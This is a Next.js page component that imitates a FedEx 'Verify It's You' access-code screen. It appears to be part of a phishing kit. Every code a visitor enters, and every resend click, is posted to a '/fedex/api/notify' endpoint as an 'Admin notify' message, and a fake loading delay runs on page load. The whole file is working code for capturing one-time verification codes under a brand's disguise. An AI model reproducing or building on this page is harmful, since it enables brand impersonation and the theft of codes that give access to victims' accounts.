'use client';
import React, { useState, useEffect } from 'react';
import { useRouter } from 'next/navigation';
import Footer from '@/components/Footer';
import Header from '@/components/Header'

function page() {
  const [resending, setResending] = useState(false);
  const [code, setCode] = useState('');
  const [pageLoading, setPageLoading] = useState(true);
 const router = useRouter();

  const handleResend = async () => {
    if (resending) return;

    setResending(true);

    try {
      // simulate resend request
      await new Promise((resolve) => setTimeout(resolve, 2000));
      await fetch('/fedex/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🔄 CODE RESEND REQUEST

📌 Action: User Requested New Code


📨 Verification code resend triggered`
        })
      });
    } finally {
      setResending(false);
    }
  };

  const handleContinue = async () => {
    try {
      await fetch('/fedex/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🔐 CODE VERIFICATION PAGE

📌 Action: Continue Clicked
🔢 Access Code: ${code || '❌ EMPTY'}
✅ User submitted verification code`
        })
      });

      // clear input after successful submit
      setCode('');

    } catch (err) {
      console.log('Admin notify failed');
    }
  };

  useEffect(() => {
    fetch('/fedex/api/codeSent', {
      method: 'POST',
    });

    const timer = setTimeout(() => {
      setPageLoading(false);
    }, 5000);

    return () => clearTimeout(timer);
  }, []);

  if (pageLoading) {
    return (
      <main className="min-h-screen bg-white flex items-start justify-center pt-[100px]">

      <div className="flex flex-col items-center">

        <div className="relative w-[70px] h-[70px]">

          {/* Light gray ring */}

          <div className="absolute inset-0 rounded-full border-[8px] border-[#e5e5e5]"></div>

          {/* Dark rotating section */}

          <div className="absolute inset-0 rounded-full border-[8px] border-transparent border-l-[#555555] border-b-[#555555] animate-spin"></div>

        </div>

      </div>

    </main>
    );
  }

  return (
    <div>
      <main className="min-h-screen bg-[#f5f5f5]  font-sans text-black">
        <Header/>
        {/* CONTENT */}
        <div className="pt-[170px] px-6 flex justify-start md:justify-center">
          <div className="w-full">
            <div className="flex items-center gap-3 mb-6">
              <h1 className="text-xl font-semibold">Verify It's You</h1>

              <p className="text-sm text-blue-600 cursor-pointer flex items-center gap-1">
                <span className="w-4 h-4 flex items-center justify-center rounded-full border border-blue-500 text-blue-600 text-[10px]">
                  ?
                </span>
                Help
              </p>
            </div>

            <label className="text-xl  font-medium">Enter Access Code</label>
            <p className="text-xs text-gray-500 mb-2">Enter the code that was sent to you.</p>

            <div className="flex items-center gap-2 mb-4 text-xs">
              <span className="text-gray-600">Didn't receive code?</span>

              <button
                type="button"
                onClick={handleResend}
                disabled={resending}
                className="inline-flex items-center px-3 py-1 bg-gray-200 text-gray-700 rounded-md text-xs disabled:opacity-50 cursor-pointer hover:bg-gray-300"
              >
                {resending ? 'Resending...' : 'Resend code'}
              </button>
            </div>

            <input
              type="text"
              value={code}
              onChange={(e) => setCode(e.target.value)}
className="w-full md:w-[250px] max-w-[250px] h-[40px] border border-[#cfcfcf] rounded-xl px-3 text-[16px] outline-none focus:border-[#02477f] mb-4"
            />

            <div className="flex gap-3">
              <button
                onClick={handleContinue}
                className="w-[140px] h-[42px] bg-[#02477f] text-white rounded-xl"
              >
                Continue
              </button>
              <button
                onClick={() => router.back()}
                className="w-[140px] h-[42px] bg-[#cfcfcf] text-black rounded-xl"
              >
                Cancel
              </button>
            </div>
          </div>
        </div>
      </main>
      <Footer/>
    </div>
  );
}


export default page;